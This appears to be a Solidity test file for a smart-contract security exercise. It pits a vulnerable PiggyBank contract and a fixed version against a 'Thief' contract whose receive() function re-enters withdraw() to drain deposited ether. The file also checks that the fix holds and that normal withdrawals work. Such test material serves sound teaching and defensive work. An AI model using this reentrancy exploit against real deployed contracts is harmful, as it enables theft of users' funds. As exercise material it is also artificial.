// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {PiggyBank} from "../src/PiggyBank.sol";
import {PiggyBankFixed} from "../src/PiggyBankFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IP { function deposit() external payable; function withdraw() external; }
contract Thief { IP p; constructor(IP _p) { p = _p; } function go() external payable { p.deposit{value: msg.value}(); p.withdraw(); } receive() external payable { if (address(p).balance >= 1 ether) p.withdraw(); } }
contract Level_T1_01_Test {
    function _deploy(bool f) internal returns (IP p) { p = f ? IP(address(new PiggyBankFixed())) : IP(address(new PiggyBank())); address v = address(0xA11CE); vm.deal(v, 5 ether); vm.prank(v); p.deposit{value: 5 ether}(); }
    function test_exploitWorksOnVulnerable() public { IP p = _deploy(false); Thief t = new Thief(p); t.go{value: 1 ether}(); require(address(t).balance == 6 ether && address(p).balance == 0, "drained"); }
    function test_exploitFailsOnFixed() public { IP p = _deploy(true); Thief t = new Thief(p); try t.go{value: 1 ether}() {} catch {} require(address(p).balance >= 5 ether && address(t).balance <= 1 ether, "safe"); }
    function _normal(IP p) internal { address u = address(0xB0B); vm.deal(u, 2 ether); vm.prank(u); p.deposit{value: 2 ether}(); vm.prank(u); p.withdraw(); require(u.balance == 2 ether, "withdrew"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
